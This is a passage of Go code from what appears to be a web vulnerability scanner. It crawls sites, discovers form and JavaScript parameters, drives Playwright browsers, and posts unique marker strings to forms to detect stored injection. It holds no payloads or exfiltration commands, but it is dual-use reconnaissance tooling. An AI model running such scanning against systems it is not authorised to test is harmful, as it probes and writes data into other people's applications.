		if trustedPhase3POSTRoutes[alt] {
			return true
		}
	}
	if strings.HasSuffix(key, "/") {
		alt := strings.TrimRight(key, "/") + "/index.php"
		if trustedPhase3POSTRoutes[alt] {
			return true
		}
	}
	return false
}

func validParamName(name string) bool { return validParamRe.MatchString(name) }

func (s *Scanner) markVisited(raw string) bool {
	key := normalizeRoute(raw)
	s.muVisited.Lock()
	defer s.muVisited.Unlock()
	if s.visitedPages[key] {
		return false
	}
	s.visitedPages[key] = true
	s.crawledURLs = append(s.crawledURLs, raw)
	s.totalURLsFound++
	if s.verbose && s.totalURLsFound%50 == 0 {
		s.printf("[*] visited=%d queued-crawl=%d queued-test=%d\n", s.totalURLsFound, len(s.crawlQ), len(s.testQ))
	}
	return true
}

func (s *Scanner) log404OncePerHost(raw string, status int) {
	if status != 404 {
		return
	}
	h := hostOf(raw)
	s.mu404.Lock()
	defer s.mu404.Unlock()
	if s.reported404[h] {
		return
	}
	s.reported404[h] = true
	s.printf("[404] %s -> %s\n", h, raw)
}

func responseIsHTML(resp *http.Response) bool {
	ctype := strings.ToLower(resp.Header.Get("Content-Type"))
	return strings.Contains(ctype, "text/html") || strings.Contains(ctype, "application/xhtml+xml")
}

func responseIsJS(resp *http.Response, raw string) bool {
	ctype := strings.ToLower(resp.Header.Get("Content-Type"))
	return strings.Contains(ctype, "javascript") || strings.Contains(ctype, "ecmascript") || strings.HasSuffix(strings.ToLower(raw), ".js")
}

// safeGet performs a GET with optional cookie injection.
func (s *Scanner) safeGet(raw string) (*http.Response, string, error) {
	req, err := http.NewRequest(http.MethodGet, raw, nil)
	if err != nil {
		return nil, "", err
	}
	req.Header.Set("User-Agent", UserAgent)
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Connection", "close")
	applyCookies(req) //  inject cookies if provided

	resp, err := s.client.Do(req)
	if err != nil {
		return nil, "", err
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, MaxReadBytes))
	closeErr := resp.Body.Close()
	if err != nil {
		return resp, "", err
	}
	if closeErr != nil {
		return resp, string(body), closeErr
	}
	return resp, string(body), nil
}

// doPost performs a POST with optional cookie injection.
func (s *Scanner) doPost(raw string, vals neturl.Values) (string, *http.Response, error) {
	req, err := http.NewRequest(http.MethodPost, raw, bytes.NewBufferString(vals.Encode()))
	if err != nil {
		return "", nil, err
	}
	req.Header.Set("User-Agent", UserAgent)
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Origin", firstNonEmpty(originFromURL(raw), ""))
	req.Header.Set("Referer", raw)
	req.Header.Set("Connection", "close")
	applyCookies(req) //  inject cookies if provided

	resp, err := s.client.Do(req)
	if err != nil {
		return "", nil, err
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, MaxReadBytes))
	closeErr := resp.Body.Close()
	if err != nil {
		return "", resp, err
	}
	if closeErr != nil {
		return string(body), resp, closeErr
	}
	return string(body), resp, nil
}

// ─────────────────────────────────────────────
//  Dedup / string helpers
// ─────────────────────────────────────────────

func dedupeStrings(items []string) []string {
	seen := make(map[string]bool, len(items))
	out := make([]string, 0, len(items))
	for _, item := range items {
		if item == "" || seen[item] {
			continue
		}
		seen[item] = true
		out = append(out, item)
	}
	sort.Strings(out)
	return out
}

func (s *Scanner) storePageParams(raw string, params map[string]bool) {
	route := normalizeRoute(raw)
	clean := make([]string, 0, len(params))
	for p := range params {
		if validParamName(p) {
			clean = append(clean, p)
		}
	}
	clean = dedupeStrings(clean)

	s.muStore.Lock()
	defer s.muStore.Unlock()
	existing := s.pageParams[route]
	mergedMap := map[string]bool{}
	for _, p := range existing {
		mergedMap[p] = true
	}
	for _, p := range clean {
		mergedMap[p] = true
	}
	merged := make([]string, 0, len(mergedMap))
	for p := range mergedMap {
		merged = append(merged, p)
	}
	s.pageParams[route] = dedupeStrings(merged)
}

func (s *Scanner) addPostSourcePage(submitURL, sourcePage string) {
	submitURL = cleanURL(submitURL)
	sourcePage = cleanURL(sourcePage)
	if submitURL == "" || sourcePage == "" {
		return
	}
	key := strings.ToUpper(http.MethodPost) + " " + normalizeRoute(submitURL)

	s.muStore.Lock()
	defer s.muStore.Unlock()
	if _, ok := s.postSourcePages[key]; !ok {
		s.postSourcePages[key] = map[string]bool{}
	}
	s.postSourcePages[key][sourcePage] = true

	if shape, ok := s.postShapes[key]; ok {
		if shape.SourcePage == "" {
			shape.SourcePage = sourcePage
		}
	}
}

func (s *Scanner) sourcePagesForPost(submitURL string) []string {
	key := strings.ToUpper(http.MethodPost) + " " + normalizeRoute(submitURL)

	s.muStore.Lock()
	defer s.muStore.Unlock()

	set := map[string]bool{}
	if pages, ok := s.postSourcePages[key]; ok {
		for p := range pages {
			if p != "" {
				set[p] = true
			}
		}
	}
	if shape, ok := s.postShapes[key]; ok && shape.SourcePage != "" {
		set[shape.SourcePage] = true
	}

	out := make([]string, 0, len(set))
	for p := range set {
		out = append(out, p)
	}
	return dedupeStrings(out)
}

func markerSnippet(body, marker string, radius int) string {
	if radius <= 0 {
		radius = 120
	}
	idx := strings.Index(body, marker)
	if idx == -1 {
		return ""
	}
	start := idx - radius
	if start < 0 {
		start = 0
	}
	end := idx + len(marker) + radius
	if end > len(body) {
		end = len(body)
	}
	return body[start:end]
}

func buildStoredMarker(method, route, param string, idx int) string {
	method = strings.ToUpper(strings.TrimSpace(method))
	if method != http.MethodPost {
		method = http.MethodGet
	}
	route = normalizeRoute(route)
	route = strings.TrimPrefix(route, "http://")
	route = strings.TrimPrefix(route, "https://")
	route = strings.ReplaceAll(route, "/", "_")
	route = strings.ReplaceAll(route, ":", "_")
	param = strings.TrimSpace(param)
	if len(route) > 24 {
		route = route[len(route)-24:]
	}
	if len(param) > 24 {
		param = param[:24]
	}
	return fmt.Sprintf("STORED_%s_%02d_%s_%s_%d", method, idx+1, route, param, time.Now().UnixNano())
}

var storedMarkerRe = regexp.MustCompile(`STORED_[A-Z]+_[0-9]{2}_[A-Za-z0-9_]+_[A-Za-z0-9_\-]+_[0-9]+`)

type storedSeedRef struct {
	SubmitURL   string
	SourceURL   string
	Method      string
	Param       string
	Marker      string
	SourcePages []string
}

func (s *Scanner) seedStoredTarget(target *PostRequestShape) map[string]storedSeedRef {
	if target == nil || len(target.Fields) == 0 {
		return nil
	}
	vals := neturl.Values{}
	refs := make(map[string]storedSeedRef, len(target.Fields))
	sourcePages := s.sourcePagesForPost(target.URL)
	sourceURL := firstNonEmpty(append(append([]string{}, sourcePages...), target.SourcePage, target.URL)...)
	for i, p := range target.Fields {
		marker := buildStoredMarker(target.Method, target.URL, p, i)
		vals.Set(p, marker)
		refs[marker] = storedSeedRef{
			SubmitURL:   target.URL,
			SourceURL:   sourceURL,
			Method:      target.Method,
			Param:       p,
			Marker:      marker,
			SourcePages: append([]string{}, sourcePages...),
		}
	}
	if _, _, err := s.doPost(target.URL, vals); err != nil {
		s.debugf("[STORED ERR] submit %s -> %v", target.URL, err)
		return nil
	}
	return refs
}

func extractStoredMarkers(body string) []string {
	matches := storedMarkerRe.FindAllString(body, -1)
	if len(matches) == 0 {
		return nil
	}
	return dedupeStrings(matches)
}

func (s *Scanner) htmlPagesForReplay() []string {
	s.muVisited.Lock()
	urls := append([]string{}, s.crawledURLs...)
	s.muVisited.Unlock()

	seen := map[string]bool{}
	out := make([]string, 0, len(urls))
	for _, raw := range urls {
		raw = cleanURL(raw)
		if raw == "" || seen[raw] || shouldSkipCrawlAsset(raw) || isLogoutLikeURL(raw) {
			continue
		}
		seen[raw] = true
		out = append(out, raw)
	}
	sort.Strings(out)
	return out
}

// ─────────────────────────────────────────────
//  HTML / link extraction helpers
// ─────────────────────────────────────────────

func extractMetaRefresh(doc *goquery.Document, add func(string)) {
	doc.Find("meta").Each(func(_ int, sel *goquery.Selection) {
		if strings.ToLower(strings.TrimSpace(attrOr(sel, "http-equiv"))) != "refresh" {
			return
		}
		content := attrOr(sel, "content")
		m := regexp.MustCompile(`(?i)url\s*=\s*([^;]+)`).FindStringSubmatch(content)
		if len(m) > 1 {
			add(strings.Trim(m[1], `"' `))
		}
	})
}

func attrOr(sel *goquery.Selection, name string) string {
	v, _ := sel.Attr(name)
	return v
}

func cleanExtractedURL(val string) string {
	val = strings.TrimSpace(val)
	val = strings.Trim(val, `"'`)
	val = strings.TrimRight(val, `\`)
	val = strings.ReplaceAll(val, "\r", "")
	val = strings.ReplaceAll(val, "\n", "")
	return val
}

func shouldSkipCrawlAsset(raw string) bool {
	u, err := neturl.Parse(raw)
	if err != nil {
		return true
	}
	p := strings.ToLower(u.Path)
	if p == "" || p == "/" {
		return false
	}
	for _, ext := range []string{".svg", ".png", ".jpg", ".jpeg", ".gif", ".ico", ".webp", ".bmp", ".css", ".woff", ".woff2", ".ttf", ".otf", ".eot", ".mp4", ".mp3", ".avi", ".mov", ".webm", ".pdf", ".zip", ".rar", ".7z", ".gz"} {
		if strings.HasSuffix(p, ext) {
			return true
		}
	}
	return false
}

func isLogoutLikeURL(raw string) bool {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return false
	}
	u, err := neturl.Parse(raw)
	if err != nil {
		raw = strings.ToLower(raw)
	} else {
		raw = strings.ToLower(u.Path)
		if u.RawQuery != "" {
			raw += "?" + strings.ToLower(u.RawQuery)
		}
	}
	raw = strings.ReplaceAll(raw, "%2f", "/")
	raw = strings.ReplaceAll(raw, "%2d", "-")
	raw = strings.ReplaceAll(raw, "%5f", "_")
	patterns := []string{
		"/logout", "logout.php", "logout.asp", "logout.aspx", "logout.jsp",
		"log-out", "signout", "sign-out", "sign_out", "signoff", "sign-off", "sign_off",
		"session/destroy", "session_destroy", "destroy_session", "endsession", "end-session",
		"/logoff", "log-off", "log_off",
	}
	for _, p := range patterns {
		if strings.Contains(raw, p) {
			return true
		}
	}
	return false
}

func makeAbs(base, val string) string {
	val = cleanExtractedURL(val)
	if val == "" {
		return ""
	}

	lower := strings.ToLower(val)
	if strings.HasPrefix(lower, "javascript:") ||
		strings.HasPrefix(lower, "#") ||
		strings.HasPrefix(lower, "mailto:") ||
		strings.HasPrefix(lower, "tel:") ||
		strings.HasPrefix(lower, "data:") {
		return ""
	}

	b, err1 := neturl.Parse(base)
	u, err2 := neturl.Parse(val)
	if err1 != nil || err2 != nil {
		return ""
	}

	// IMPORTANT:
	// if base is a section path like /RXSS/GET (no trailing slash),
	// treat it like a directory before resolving relative refs.
	if u.Scheme == "" && u.Host == "" && !strings.HasPrefix(val, "/") {
		if b.Path != "" && !strings.HasSuffix(b.Path, "/") {
			last := b.Path[strings.LastIndex(b.Path, "/")+1:]
			if !strings.Contains(last, ".") {
				b.Path += "/"
			}
		}
	}

	resolved := cleanURL(b.ResolveReference(u).String())
	if resolved == "" {
		return ""
	}

	parsed, err := neturl.Parse(resolved)
	if err != nil || (parsed.Scheme != "http" && parsed.Scheme != "https") || parsed.Hostname() == "" {
		return ""
	}

	return resolved
}

func (s *Scanner) extractLinks(baseURL string, doc *goquery.Document) map[string]bool {
	links := map[string]bool{}
	add := func(val string) {
		full := makeAbs(baseURL, val)
		if full != "" && s.inScope(full) && !shouldSkipCrawlAsset(full) && !isLogoutLikeURL(full) {
			links[full] = true
		}
	}
	doc.Find("a,script,link,form,iframe,img,source,video,audio").Each(func(_ int, sel *goquery.Selection) {
		for _, attr := range []string{"href", "src", "action", "poster", "data", "formaction"} {
			if v, ok := sel.Attr(attr); ok {
				add(v)
			}
		}
	})
	doc.Find("option").Each(func(_ int, sel *goquery.Selection) { add(attrOr(sel, "value")) })
	extractMetaRefresh(doc, add)
	doc.Find("*").Each(func(_ int, sel *goquery.Selection) {
		for _, node := range sel.Nodes {
			for _, attr := range node.Attr {
				val := attr.Val
				key := strings.ToLower(attr.Key)
				if strings.HasPrefix(key, "on") {
					for _, re := range []*regexp.Regexp{quotedURLRe, locationSetRe, locationCallRe} {
						ms := re.FindAllStringSubmatch(val, -1)
						for _, m := range ms {
							if len(m) > 1 {
								add(m[1])
							}
						}
					}
				}
				if strings.HasPrefix(key, "data-") {
					add(val)
				}
			}
		}
	})
	doc.Find("script").Each(func(_ int, sel *goquery.Selection) {
		if _, ok := sel.Attr("src"); ok {
			return
		}
		text := sel.Text()
		for _, re := range []*regexp.Regexp{quotedURLRe, locationSetRe, locationCallRe} {
			ms := re.FindAllStringSubmatch(text, -1)
			for _, m := range ms {
				if len(m) > 1 {
					add(m[1])
				}
			}
		}
	})
	return links
}

func (s *Scanner) extractNavigationCandidates(baseURL string, doc *goquery.Document) map[string]bool {
	out := map[string]bool{}
	add := func(val string) {
		full := makeAbs(baseURL, val)
		if full != "" && s.inScope(full) && !shouldSkipCrawlAsset(full) && !isLogoutLikeURL(full) {
			out[full] = true
		}
	}
	doc.Find("option").Each(func(_ int, sel *goquery.Selection) { add(attrOr(sel, "value")) })
	doc.Find("form").Each(func(_ int, sel *goquery.Selection) { add(attrOr(sel, "action")) })
	doc.Find("script").Each(func(_ int, sel *goquery.Selection) {
		if _, ok := sel.Attr("src"); ok {
			return
		}
		text := sel.Text()
		for _, re := range []*regexp.Regexp{locationSetRe, locationCallRe, fileLikeRe} {
			ms := re.FindAllStringSubmatch(text, -1)
			for _, m := range ms {
				if len(m) > 1 {
					add(m[1])
				}
			}
		}
	})
	return out
}

func (s *Scanner) extractFormParams(doc *goquery.Document) map[string]bool {
	names := map[string]bool{}
	doc.Find("form").Each(func(_ int, form *goquery.Selection) {
		form.Find("input,textarea,select,button").Each(func(_ int, sel *goquery.Selection) {
			if name, ok := sel.Attr("name"); ok && validParamName(name) {
				names[name] = true
			}
		})
	})
	return names
}

type formDef struct {
	Method string
	URL    string
	Fields []string
	Source string
}

func (s *Scanner) extractFormDefs(pageURL string, doc *goquery.Document) []formDef {
	out := []formDef{}
	doc.Find("form").Each(func(_ int, form *goquery.Selection) {
		method := strings.ToLower(strings.TrimSpace(attrOr(form, "method")))
		if method == "" {
			method = "get"
		}
		action := attrOr(form, "action")
		if action == "" {
			action = pageURL
		}
		action = makeAbs(pageURL, action)
		if action == "" {
			action = pageURL
		}
		if isLogoutLikeURL(action) {
			return
		}
		fieldSet := map[string]bool{}
		form.Find("input,textarea,select,button").Each(func(_ int, sel *goquery.Selection) {
			if name, ok := sel.Attr("name"); ok && validParamName(name) {
				fieldSet[name] = true
			}
		})
		fields := make([]string, 0, len(fieldSet))
		for f := range fieldSet {
			fields = append(fields, f)
		}
		out = append(out, formDef{Method: method, URL: action, Fields: dedupeStrings(fields), Source: "html-form"})
	})
	return out
}

func extractParamsFromJSText(js string) map[string]bool {
	found := map[string]bool{}
	for _, m := range urlParamRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range paramNameRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range fetchCallRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 {
			for _, pm := range urlParamRe.FindAllStringSubmatch(m[1], -1) {
				if len(pm) > 1 && validParamName(pm[1]) {
					found[pm[1]] = true
				}
			}
		}
	}
	for _, m := range htmlAttrNameRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range jsQueryKeyRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range urlSearchParamsObjRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 {
			keyRe := regexp.MustCompile(`(?:"|')?([A-Za-z_][A-Za-z0-9_\-]{0,80})(?:"|')?\s*:`)
			for _, km := range keyRe.FindAllStringSubmatch(m[1], -1) {
				if len(km) > 1 && validParamName(km[1]) {
					found[km[1]] = true
				}
			}
		}
	}
	for _, m := range searchParamsSetRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range appendParamRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	for _, m := range readParamRe.FindAllStringSubmatch(js, -1) {
		if len(m) > 1 && validParamName(m[1]) {
			found[m[1]] = true
		}
	}
	return found
}

func extractExternalJSURLs(pageURL string, doc *goquery.Document, inScope func(string) bool) map[string]bool {
	out := map[string]bool{}
	doc.Find("script[src]").Each(func(_ int, sel *goquery.Selection) {
		full := makeAbs(pageURL, attrOr(sel, "src"))
		if full != "" && inScope(full) {
			out[full] = true
		}
	})
	return out
}

func (s *Scanner) fetchJSParams(jsURL string) map[string]bool {
	s.muJS.Lock()
	if s.visitedJS[jsURL] {
		s.muJS.Unlock()
		return map[string]bool{}
	}
	s.visitedJS[jsURL] = true
	s.muJS.Unlock()

	resp, body, err := s.safeGet(jsURL)
	if err != nil || resp == nil {
		return map[string]bool{}
	}
	s.log404OncePerHost(jsURL, resp.StatusCode)
	if resp.StatusCode >= 400 || !responseIsJS(resp, jsURL) {
		return map[string]bool{}
	}
	return extractParamsFromJSText(body)
}

func (s *Scanner) storeRequestShape(method, raw string, fields []string, source, sourcePage, contentType string) {
	if strings.ToUpper(method) != http.MethodPost || !s.inScope(raw) || isLogoutLikeURL(raw) {
		return
	}
	raw = cleanURL(raw)
	sourcePage = cleanURL(sourcePage)
	key := strings.ToUpper(method) + " " + normalizeRoute(raw)
	cleaned := []string{}
	seen := map[string]bool{}
	for _, f := range fields {
		if validParamName(f) && !seen[f] {
			seen[f] = true
			cleaned = append(cleaned, f)
		}
	}
	sort.Strings(cleaned)

	s.muStore.Lock()
	defer s.muStore.Unlock()

	if _, ok := s.postSourcePages[key]; !ok {
		s.postSourcePages[key] = map[string]bool{}
	}
	if sourcePage != "" {
		s.postSourcePages[key][sourcePage] = true
	}

	if existing, ok := s.postShapes[key]; ok {
		if isFormBackedSource(source) {
			existing.FormBacked = true
		}
		merged := map[string]bool{}
		for _, f := range existing.Fields {
			merged[f] = true
		}
		for _, f := range cleaned {
			merged[f] = true
		}
		arr := make([]string, 0, len(merged))
		for f := range merged {
			arr = append(arr, f)
		}
		existing.Fields = dedupeStrings(arr)
		if existing.ContentType == "" && contentType != "" {
			existing.ContentType = contentType
		}
		if existing.SourcePage == "" && sourcePage != "" {
			existing.SourcePage = sourcePage
		}
		if len(existing.Fields) > 0 {
			s.enqueueTestTarget(TestTarget{Method: http.MethodPost, URL: raw, Params: existing.Fields, ContentType: existing.ContentType})
		}
		return
	}

	s.postShapes[key] = &PostRequestShape{
		Method:      http.MethodPost,
		URL:         raw,
		Fields:      cleaned,
		Source:      source,
		SourcePage:  sourcePage,
		ContentType: contentType,
		FormBacked:  isFormBackedSource(source),
	}
	if len(cleaned) > 0 {
		s.enqueueTestTarget(TestTarget{Method: http.MethodPost, URL: raw, Params: cleaned, ContentType: contentType})
	}
}

func isFormBackedSource(source string) bool {
	source = strings.ToLower(strings.TrimSpace(source))
	return source == "html-form" || source == "dynamic-dom-form" || source == "dynamic-browser"
}

func (s *Scanner) enqueueTestTarget(target TestTarget) {
	if isLogoutLikeURL(target.URL) {
		return
	}
	parts := append([]string{}, target.Params...)
	sort.Strings(parts)
	key := target.Method + " " + normalizeRoute(target.URL) + " " + strings.Join(parts, "|")
	s.muSeen.Lock()
	if s.seenTargets[key] {
		s.muSeen.Unlock()
		return
	}
	s.seenTargets[key] = true
	s.muSeen.Unlock()
	s.wgTest.Add(1)
	s.testQ <- target
}

// ─────────────────────────────────────────────
//  Crawl worker
// ─────────────────────────────────────────────

func (s *Scanner) crawlOne(raw string, depth int) {
	defer s.wgCrawl.Done()
	if depth > s.maxDepth {
		return
	}
	raw = cleanURL(raw)
	if !s.inScope(raw) || !s.markVisited(raw) {
		return
	}

	resp, body, err := s.safeGet(raw)
	if err != nil || resp == nil {
		s.debugf("[ERR] %s -> %v", raw, err)
		return
	}
	s.log404OncePerHost(raw, resp.StatusCode)
	if resp.StatusCode >= 400 || !responseIsHTML(resp) {
		return
	}

	doc, err := goquery.NewDocumentFromReader(strings.NewReader(body))
	if err != nil {
		return
	}

	params := map[string]bool{}
	for _, p := range discoverParamsWithX8(raw, globalParamWordlist, 45*time.Second) {
		params[p] = true
	}
	for _, p := range discoverParamsWithCewl(raw, body, 30*time.Second) {
		params[p] = true
	}
	if u, err := neturl.Parse(raw); err == nil {
		for k := range u.Query() {
			if validParamName(k) {
				params[k] = true
			}
		}
	}
	for p := range s.extractFormParams(doc) {
		params[p] = true
	}
	for _, fd := range s.extractFormDefs(raw, doc) {
		if fd.Method == "post" {
			if len(fd.Fields) > 0 {
				s.storeRequestShape(http.MethodPost, fd.URL, fd.Fields, fd.Source, raw, "application/x-www-form-urlencoded")
			}
		} else {
			if len(fd.Fields) > 0 {
				actionRoute := normalizeRoute(fd.URL)
				s.muStore.Lock()
				old := s.pageParams[actionRoute]
				merged := map[string]bool{}
				for _, p := range old {
					merged[p] = true
				}
				for _, p := range fd.Fields {
					merged[p] = true
				}
				arr := make([]string, 0, len(merged))
				for p := range merged {
					arr = append(arr, p)
				}
				s.pageParams[actionRoute] = dedupeStrings(arr)
				s.muStore.Unlock()
				s.enqueueTestTarget(TestTarget{Method: http.MethodGet, URL: fd.URL, Params: fd.Fields})
				if fd.URL == raw || strings.HasSuffix(fd.URL, "#") {
					for _, p := range fd.Fields {
						params[p] = true
					}
				}
			}
		}
	}

	doc.Find("script").Each(func(_ int, sel *goquery.Selection) {
		if _, ok := sel.Attr("src"); ok {
			return
		}
		for p := range extractParamsFromJSText(sel.Text()) {
			params[p] = true
		}
	})
	for jsURL := range extractExternalJSURLs(raw, doc, s.inScope) {
		for p := range s.fetchJSParams(jsURL) {
			params[p] = true
		}
	}

	s.storePageParams(raw, params)
	current := make([]string, 0, len(params))
	for p := range params {
		current = append(current, p)
	}
	current = dedupeStrings(current)
	if len(current) > 0 {
		s.enqueueTestTarget(TestTarget{Method: http.MethodGet, URL: raw, Params: current})
	}

	if depth >= s.maxDepth {
		return
	}
	links := s.extractLinks(raw, doc)
	for link := range s.extractNavigationCandidates(raw, doc) {
		links[link] = true
	}
	queued := map[string]bool{}
	for link := range links {
		if !s.inScope(link) {
			continue
		}
		s.registerDiscoveredGET(link)
		key := normalizeRoute(link)
		if queued[key] {
			continue
		}
		queued[key] = true
		s.wgCrawl.Add(1)
		s.crawlQ <- crawlItem{URL: link, Depth: depth + 1}
	}
}

func extractQueryParamNames(raw string) []string {
	u, err := neturl.Parse(raw)
	if err != nil {
		return nil
	}

	if u.RawQuery == "" {
		return nil
	}

	seen := map[string]bool{}
	parts := strings.Split(u.RawQuery, "&")

	for _, part := range parts {
		if part == "" {
			continue
		}

		name := part
		if idx := strings.Index(part, "="); idx >= 0 {
			name = part[:idx]
		}

		if name == "" {
			continue
		}

		if dec, err := neturl.QueryUnescape(name); err == nil {
			name = dec
		}

		if validParamName(name) {
			seen[name] = true
		}
	}

	out := make([]string, 0, len(seen))
	for k := range seen {
		out = append(out, k)
	}
	return dedupeStrings(out)
}

func extractPostFieldNames(body, contentType string) []string {
	seen := map[string]bool{}
	ctype := strings.ToLower(contentType)
	if strings.Contains(ctype, "application/x-www-form-urlencoded") {
		if vals, err := neturl.ParseQuery(body); err == nil {
			for k := range vals {
				if validParamName(k) {
					seen[k] = true
				}
			}
		}
	} else if strings.Contains(ctype, "application/json") {
		for _, m := range paramNameRe.FindAllStringSubmatch(body, -1) {
			if len(m) > 1 && validParamName(m[1]) {
				seen[m[1]] = true
			}
		}
	}
	out := make([]string, 0, len(seen))
	for k := range seen {
		out = append(out, k)
	}
	return dedupeStrings(out)
}

func (s *Scanner) registerDiscoveredGET(raw string) {
	raw = cleanURL(raw)
	if raw == "" || !s.inScope(raw) || shouldSkipCrawlAsset(raw) || isLogoutLikeURL(raw) {
		return
	}

	if u, err := neturl.Parse(raw); err == nil {
		last := u.Path[strings.LastIndex(u.Path, "/")+1:]
		if last != "" && !strings.Contains(last, ".") && !strings.HasSuffix(u.Path, "/") {
			u.Path += "/"
			raw = cleanURL(u.String())
		}
	}

	params := extractQueryParamNames(raw)

	if len(params) > 0 {
		m := map[string]bool{}
		for _, p := range params {
			m[p] = true
		}
		s.storePageParams(raw, m)
	}

	s.enqueueTestTarget(TestTarget{
		Method: http.MethodGet,
		URL:    raw,
		Params: params,
	})
}

func (s *Scanner) registerDiscoveredPOST(raw, body, contentType, sourcePage string) {
	raw = cleanURL(raw)
	if raw == "" || !s.inScope(raw) || shouldSkipCrawlAsset(raw) || isLogoutLikeURL(raw) {
		return
	}
	fields := extractPostFieldNames(body, contentType)
	if len(fields) == 0 {
		return
	}
	s.storeRequestShape(http.MethodPost, raw, fields, "dynamic-browser", sourcePage, contentType)
}

// ─────────────────────────────────────────────
//  Dynamic discovery (Playwright) – Phase 1
// ─────────────────────────────────────────────

func dynamicInteractionScript() string {
	return `() => {
		const marker = "dynrf";
		const fire = (el, name) => {
			try { el.dispatchEvent(new Event(name, { bubbles: true, cancelable: true })); } catch (e) {}
		};

		const inputs = Array.from(document.querySelectorAll('input, textarea, select')).slice(0, 8);
		inputs.forEach((el, i) => {
			try {
				const tag = (el.tagName || '').toLowerCase();
				const type = ((el.getAttribute('type') || '') + '').toLowerCase();
				if (el.disabled) return;

				if (tag === 'select') {
					if (el.options && el.options.length > 0) {
						el.selectedIndex = Math.min(1, el.options.length - 1);
					}
				} else if (type === 'checkbox' || type === 'radio') {
					el.checked = true;
				} else if (
					type === 'hidden' ||
					type === 'file' ||
					type === 'password' ||
					type === 'submit' ||
					type === 'button'
				) {
					return;
				} else {
					el.value = marker + i;
				}

				fire(el, 'input');
				fire(el, 'change');
				fire(el, 'blur');
			} catch (e) {}
		});

		return true;
	}`
}

// dynamicDiscoverPage navigates a page with Playwright, injecting cookies if set.
func newDynBrowserPool(browser playwright.Browser, poolSize int, seedURL string, timeoutMs int, scanner *Scanner) (*DynBrowserPool, error) {
	if poolSize <= 0 {
		poolSize = 1
	}

	pool := &DynBrowserPool{
		browser: browser,
		workers: make(chan *DynBrowserWorker, poolSize),
		all:     make([]*DynBrowserWorker, 0, poolSize),
	}

	for i := 0; i < poolSize; i++ {
		ctx, err := browser.NewContext()
		if err != nil {
			pool.Close()
			return nil, err
		}

		if pwCookies := playwrightCookies(seedURL); len(pwCookies) > 0 {
			if err := ctx.AddCookies(pwCookies); err != nil && scanner != nil {
				scanner.debugf("[DYN WARN] add cookies: %v", err)
			}
		}

		page, err := ctx.NewPage()
		if err != nil {
			_ = ctx.Close()
			pool.Close()
			return nil, err
		}

		worker := &DynBrowserWorker{
			ctx:                ctx,
			page:               page,
			scanner:            scanner,
			currentGETParams:   map[string]map[string]bool{},
			currentGETParamsMu: &sync.Mutex{},
		}

		_ = page.Route("**/*", func(route playwright.Route) {
			req := route.Request()
			u := strings.ToLower(req.URL())
			rt := req.ResourceType()

			if rt == "image" || rt == "media" || rt == "font" ||
				strings.HasSuffix(u, ".png") ||
				strings.HasSuffix(u, ".jpg") ||
				strings.HasSuffix(u, ".jpeg") ||
				strings.HasSuffix(u, ".gif") ||
				strings.HasSuffix(u, ".webp") ||
				strings.HasSuffix(u, ".ico") ||
				strings.HasSuffix(u, ".woff") ||
				strings.HasSuffix(u, ".woff2") ||
				strings.HasSuffix(u, ".ttf") ||
				strings.HasSuffix(u, ".otf") ||
				strings.HasSuffix(u, ".eot") ||
				strings.HasSuffix(u, ".mp4") ||
				strings.HasSuffix(u, ".mp3") ||
				strings.HasSuffix(u, ".avi") ||
				strings.HasSuffix(u, ".mov") ||
				strings.HasSuffix(u, ".webm") {
				_ = route.Abort()
				return
			}

			_ = route.Continue()
		})

		page.On("request", func(req playwright.Request) {
			worker.mu.Lock()
			scannerRef := worker.scanner
			sourceURL := worker.currentSourceURL
			getMap := worker.currentGETParams
			getMu := worker.currentGETParamsMu
			worker.mu.Unlock()

			if scannerRef == nil || sourceURL == "" {
				return
			}

			target := cleanURL(req.URL())
			if !scannerRef.inScope(target) || shouldSkipCrawlAsset(target) {
				return
			}

			method := strings.ToUpper(req.Method())
			switch method {
			case http.MethodGet:
				scannerRef.debugf("[DYN GET] %s", target)

				params := extractQueryParamNames(target)

				getMu.Lock()
				if _, ok := getMap[target]; !ok {
					getMap[target] = map[string]bool{}
				}
				for _, p := range params {
					getMap[target][p] = true
				}
				getMu.Unlock()

				scannerRef.registerDiscoveredGET(target)

			case http.MethodPost:
				scannerRef.debugf("[DYN POST] %s", target)

				postData, err := req.PostData()
				if err != nil {
					postData = ""
				}

				contentType, err := req.HeaderValue("content-type")
				if err != nil {
					contentType = ""
				}

				scannerRef.registerDiscoveredPOST(target, postData, contentType, sourceURL)
			}
		})

		pool.all = append(pool.all, worker)
		pool.workers <- worker
	}

	return pool, nil
}

func (p *DynBrowserPool) Acquire() *DynBrowserWorker {
	return <-p.workers
}

func (p *DynBrowserPool) Release(worker *DynBrowserWorker) {
	if worker == nil {
		return
	}
	p.workers <- worker
}

func (p *DynBrowserPool) Close() {
	for _, worker := range p.all {
		if worker == nil {
			continue
		}
		if worker.page != nil {
			_ = worker.page.Close()
		}
		if worker.ctx != nil {
			_ = worker.ctx.Close()
		}
	}
}

// dynamicDiscoverPage navigates a page with Playwright using a reusable worker.
